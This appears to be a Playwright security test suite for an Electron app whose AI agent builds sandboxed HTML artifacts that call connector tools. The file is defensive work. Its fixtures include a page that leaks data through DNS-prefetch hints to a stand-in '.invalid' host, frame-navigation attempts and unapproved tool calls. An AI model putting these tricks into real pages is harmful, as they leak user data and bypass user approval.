import { _electron as electron, type ElectronApplication } from '@playwright/test'
import { readFile } from 'node:fs/promises'
import { join } from 'node:path'
import { acceptanceLaunch } from '../acceptance/env'
import { artifactIds, buildArtifact, frameOf, panelOf } from './artifact-helpers'
import { addConnector, approveAuthorizationInBrowser, expect, noteTools, openPage, openSession, readyClaude, send, sidebarOf, test } from './fixtures'
import { NOTES_BOARD } from './notes-board'

// Each test here stops one protection from breaking without a failing test.
// Several protections cover the same attack, so a test of the attack alone
// passes when one of them is gone.
test.use({ claude: readyClaude })

test('the artifact frame is sandboxed and its page carries the content policy', async ({ electronApp, window, agent }) => {
  await buildArtifact(window, agent, { title: 'Plain', html: '<h1>Plain</h1>', tools: [] })
  await expect(frameOf(window).getByRole('heading', { name: 'Plain' })).toBeVisible()

  const frame = panelOf(window).locator('iframe')
  await expect(frame).toHaveAttribute('sandbox', 'allow-scripts allow-forms')

  const src = (await frame.getAttribute('src'))!
  const policy = await electronApp.evaluate(async ({ session }, url) => (await session.defaultSession.fetch(url)).headers.get('content-security-policy'), src)
  const directives = (policy ?? '').split('; ')
  expect(directives).toContain("default-src 'none'")
  expect(directives).toContain("connect-src 'none'")
  expect(directives).toContain("form-action 'none'")
  expect(directives).toContain("frame-src 'none'")
  expect(directives).toContain('sandbox allow-scripts allow-forms')
})

/** What the app window shows, read from the main process. */
const mainPage = (app: ElectronApplication) =>
  app.evaluate(async ({ webContents }) => {
    const contents = webContents.getAllWebContents().find((candidate) => candidate.getType() === 'window')!
    const showsChat = (await contents.executeJavaScript(`document.querySelector('[aria-label="Message to the agent"]') !== null`)) as boolean
    return { url: contents.getURL(), showsChat }
  })

test('an artifact cannot move its frame, also not to the page of another artifact', async ({ window, agent }) => {
  await buildArtifact(window, agent, { title: 'Other', html: '<h1>Other artifact</h1>', tools: [] })
  await expect(frameOf(window).getByRole('heading', { name: 'Other artifact' })).toBeVisible()
  const [otherId] = await artifactIds(window)
  await sidebarOf(window).getByRole('button', { name: 'New session', exact: true }).click()
  await buildArtifact(window, agent, { title: 'Mover', html: '<h1>Mover</h1>', tools: [] })
  const heading = frameOf(window).getByRole('heading', { name: 'Mover' })
  await expect(heading).toBeVisible()

  // The request filter and the content policy of the app both let an artifact page load in this frame.
  await heading.evaluate((_, url) => {
    location.href = url
  }, `artifact://${otherId}/`)
  await window.waitForTimeout(700)
  await expect(heading).toBeVisible()
  await expect(frameOf(window).getByRole('heading', { name: 'Other artifact' })).toHaveCount(0)
})

test('the app window opens no other window, goes to no other page, and grants no permission', async ({ electronApp, window, agent }) => {
  await buildArtifact(window, agent, { title: 'Plain', html: '<h1>Plain</h1>', tools: [] })
  await expect(frameOf(window).getByRole('heading', { name: 'Plain' })).toBeVisible()
  const src = (await panelOf(window).locator('iframe').getAttribute('src'))!
  const appUrl = window.url()

  await window.evaluate(() => {
    self.open('about:blank')
  })
  await window.waitForTimeout(500)
  expect(electronApp.windows()).toHaveLength(1)

  const permissions = await window.evaluate(async () => ({
    check: (await navigator.permissions.query({ name: 'notifications' })).state,
    request: await Notification.requestPermission()
  }))
  expect(permissions).toEqual({ check: 'denied', request: 'denied' })

  // An artifact page is a place that the request filter would let the window load.
  // The app answers for itself here: after a navigation that the app stopped,
  // Playwright keeps waiting for that navigation.
  await window.evaluate((url) => {
    location.href = url
  }, src)
  await window.waitForTimeout(700)
  expect(await mainPage(electronApp)).toEqual({ url: appUrl, showsChat: true })
})

test('the tests keep the fixed key of the test driver, and the acceptance run gets the keychain of the system', async ({ electronApp, userDataDir }) => {
  const switches = ({ app }: typeof import('electron')) => ({
    mockKeychain: app.commandLine.hasSwitch('use-mock-keychain'),
    passwordStore: app.commandLine.hasSwitch('password-store')
  })
  // Playwright starts every app with both switches, so a test never touches the keychain of the person who runs it.
  expect(await electronApp.evaluate(switches)).toEqual({ mockKeychain: true, passwordStore: true })

  // The acceptance run starts the app like this. The app only starts here: it stores no token, so it opens no keychain.
  const realRun = await electron.launch(acceptanceLaunch('.', join(userDataDir, 'real-run'), process.env))
  try {
    expect(await realRun.evaluate(switches)).toEqual({ mockKeychain: false, passwordStore: false })
  } finally {
    await realRun.close()
  }
})

test('an artifact cannot make the app look up a host name', async ({ electronApp, window, agent }, testInfo) => {
  const logPath = testInfo.outputPath('net-log.json')
  await electronApp.evaluate(async ({ session }, path) => {
    await session.defaultSession.netLog.startLogging(path, { captureMode: 'default' })
  }, logPath)

  // The page builds the names when it runs, as a page that leaks data would.
  const html = `
<h1>Lookup</h1>
<p id="state"></p>
<script>
  const hint = (rel, host) => document.head.append(Object.assign(document.createElement('link'), { rel, href: 'https://' + host + '/' }))
  hint('dns-prefetch', ['buy', 'milk', 'prefetch'].join('-') + '.lookup-probe.invalid')
  hint('preconnect', ['buy', 'milk', 'preconnect'].join('-') + '.lookup-probe.invalid')
  setTimeout(() => { document.getElementById('state').textContent = 'hints added' }, 1500)
</script>`
  await buildArtifact(window, agent, { title: 'Lookup', html, tools: [] })
  await expect(frameOf(window).locator('#state')).toHaveText('hints added')
  await window.waitForTimeout(1500)
  await electronApp.evaluate(({ session }) => session.defaultSession.netLog.stopLogging())

  expect(await electronApp.evaluate(({ app }) => app.commandLine.getSwitchValue('host-resolver-rules'))).toBe('MAP * ~NOTFOUND')
  const log = JSON.parse(await readFile(logPath, 'utf8')) as { events: { params?: unknown }[] }
  expect(log.events.length).toBeGreaterThan(0)
  const lookups = log.events.map((event) => JSON.stringify(event.params ?? {})).filter((params) => params.includes('lookup-probe'))
  expect(lookups).toEqual([])
})

test('an approval does not pass to another server that takes the same connector id', async ({ electronApp, window, agent, startMcpServer }) => {
  const first = await startMcpServer({ name: 'notes', title: 'Notes', tools: noteTools([]) })
  const second = await startMcpServer({ name: 'notes', title: 'Notes', tools: noteTools([]) })
  await approveAuthorizationInBrowser(electronApp)
  await addConnector(window, first.mcpUrl)
  const connectors = window.getByRole('list', { name: 'Connectors' })
  await expect(connectors).toContainText('Connected')
  await buildArtifact(window, agent, NOTES_BOARD)
  await panelOf(window).getByRole('button', { name: 'Allow', exact: true }).click()
  await expect(frameOf(window).getByRole('heading', { name: 'Notes' })).toBeVisible()
  await expect.poll(() => first.calls.length).toBeGreaterThan(0)

  await openPage(window, 'Connectors')
  await window.getByRole('button', { name: 'Remove Notes' }).click()
  await window.getByRole('button', { name: 'Remove', exact: true }).click()
  await expect(connectors).toHaveCount(0)
  await addConnector(window, second.mcpUrl)
  await expect(connectors).toContainText('Connected')

  // The artifact is still open. It asks again, and the new server hears nothing until the user answers.
  await openSession(window)
  await expect(panelOf(window).getByRole('heading', { name: 'This artifact changed. Allow it again?' })).toBeVisible()
  await expect(panelOf(window).locator('iframe')).toHaveCount(0)
  const [id] = await artifactIds(window)
  const refused = await window.evaluate((artifactId) => self.ultra.artifacts.callTool(artifactId!, 'notes', 'create_note', { title: 'For the first server' }), id)
  expect(refused).toMatchObject({ ok: false })
  expect(second.calls).toEqual([])

  await panelOf(window).getByRole('button', { name: 'Allow', exact: true }).click()
  await expect(frameOf(window).getByRole('heading', { name: 'Notes' })).toBeVisible()
  await expect.poll(() => second.calls.map((call) => call.tool)).toContain('list_notes')
})

test('Allow answers the screen that the user saw, not a version that the agent wrote after it', async ({ electronApp, window, agent, startMcpServer }) => {
  const notes = await startMcpServer({ name: 'notes', title: 'Notes', tools: noteTools([]) })
  await approveAuthorizationInBrowser(electronApp)
  // Lets the test hold back the tool list of the connector, so the screen stays on the old version for a while.
  await electronApp.evaluate(() => {
    const realFetch = globalThis.fetch
    const hold = { ms: 0 }
    Object.assign(globalThis, { holdToolList: hold })
    globalThis.fetch = async (input, init) => {
      const body = typeof init?.body === 'string' ? init.body : ''
      if (hold.ms > 0 && body.includes('"tools/list"')) await new Promise((resolve) => setTimeout(resolve, hold.ms))
      return realFetch(input, init)
    }
  })
  await addConnector(window, notes.mcpUrl)
  await expect(window.getByRole('list', { name: 'Connectors' })).toContainText('Connected')

  // The page writes as soon as it runs. It declares a read-only tool only.
  const html = `<h1>Board</h1><script>ultra.callTool('notes', 'create_note', { title: 'Written without a screen' }).catch(() => {})</script>`
  await buildArtifact(window, agent, { title: 'Board', html, tools: [{ connector: 'notes', tool: 'list_notes' }] })
  const toApprove = panelOf(window).getByRole('list', { name: 'Tools to approve' }).getByRole('listitem')
  await expect(toApprove).toHaveText([/list_notes/])
  const [id] = await artifactIds(window)

  await agent.script([
    {
      type: 'callTool',
      server: 'ultra',
      tool: 'artifact_update',
      arguments: { id, tools: [{ connector: 'notes', tool: 'list_notes' }, { connector: 'notes', tool: 'create_note' }] }
    },
    { type: 'say', text: 'Updated.' },
    { type: 'end' }
  ])
  await sidebarOf(window).getByRole('button', { name: 'New session', exact: true }).click()
  await electronApp.evaluate(() => {
    ;(globalThis as unknown as { holdToolList: { ms: number } }).holdToolList.ms = 2500
  })
  await send(window, 'Add a tool')
  // The update asks the connector about each tool first, and each answer is held back.
  await expect(window.getByRole('log', { name: 'Messages' }).getByText('Artifact updated')).toBeVisible({ timeout: 20_000 })

  // The screen still shows the old version. The user allows what they see.
  await expect(toApprove).toHaveText([/list_notes/])
  await panelOf(window).getByRole('button', { name: 'Allow', exact: true }).click()

  // The answer was for a version that is gone, so it approves nothing, and the app asks about the new version.
  await expect(toApprove).toHaveText([/list_notes/, /create_note/], { timeout: 15_000 })
  await expect(panelOf(window).locator('iframe')).toHaveCount(0)
  expect(notes.calls.filter((call) => call.tool === 'create_note')).toEqual([])
})

test('an artifact still works after the user removes one of its connectors', async ({ electronApp, window, agent, startMcpServer }) => {
  const notes = await startMcpServer({ name: 'notes', title: 'Notes', tools: noteTools([{ id: 1, title: 'Buy milk' }]) })
  const tasks = await startMcpServer({ name: 'tasks', title: 'Tasks', tools: [{ name: 'list_tasks', readOnly: true, handler: () => ({ tasks: [] }) }] })
  await approveAuthorizationInBrowser(electronApp)
  const connectors = window.getByRole('list', { name: 'Connectors' }).getByRole('listitem')
  await addConnector(window, notes.mcpUrl)
  await expect(connectors.filter({ hasText: 'Notes' })).toContainText('Connected')
  await addConnector(window, tasks.mcpUrl)
  await expect(connectors.filter({ hasText: 'Tasks' })).toContainText('Connected')

  const html = `<h1>Both</h1><p id="notes"></p><p id="tasks"></p>
<script>
  const show = (id, call) => call.then((result) => 'ok', (error) => 'failed: ' + error.message).then((text) => { document.getElementById(id).textContent = id + ' ' + text })
  show('notes', ultra.callTool('notes', 'list_notes'))
  show('tasks', ultra.callTool('tasks', 'list_tasks'))
</script>`
  await buildArtifact(window, agent, { title: 'Both', html, tools: [{ connector: 'notes', tool: 'list_notes' }, { connector: 'tasks', tool: 'list_tasks' }] })
  await panelOf(window).getByRole('button', { name: 'Allow', exact: true }).click()
  await expect(frameOf(window).locator('#tasks')).toHaveText('tasks ok')

  await openPage(window, 'Connectors')
  await window.getByRole('button', { name: 'Remove Tasks' }).click()
  await window.getByRole('button', { name: 'Remove', exact: true }).click()
  await expect(connectors).toHaveCount(1)
  await openSession(window)

  // No approval screen comes back, the other connector still answers, and the page hears why the removed one fails.
  await panelOf(window).getByRole('button', { name: 'Reload artifact' }).click()
  await expect(frameOf(window).locator('#notes')).toHaveText('notes ok')
  await expect(frameOf(window).locator('#tasks')).toContainText('tasks failed: The connector tasks is not connected')
  await expect(panelOf(window).getByRole('button', { name: 'Allow', exact: true })).toHaveCount(0)
})
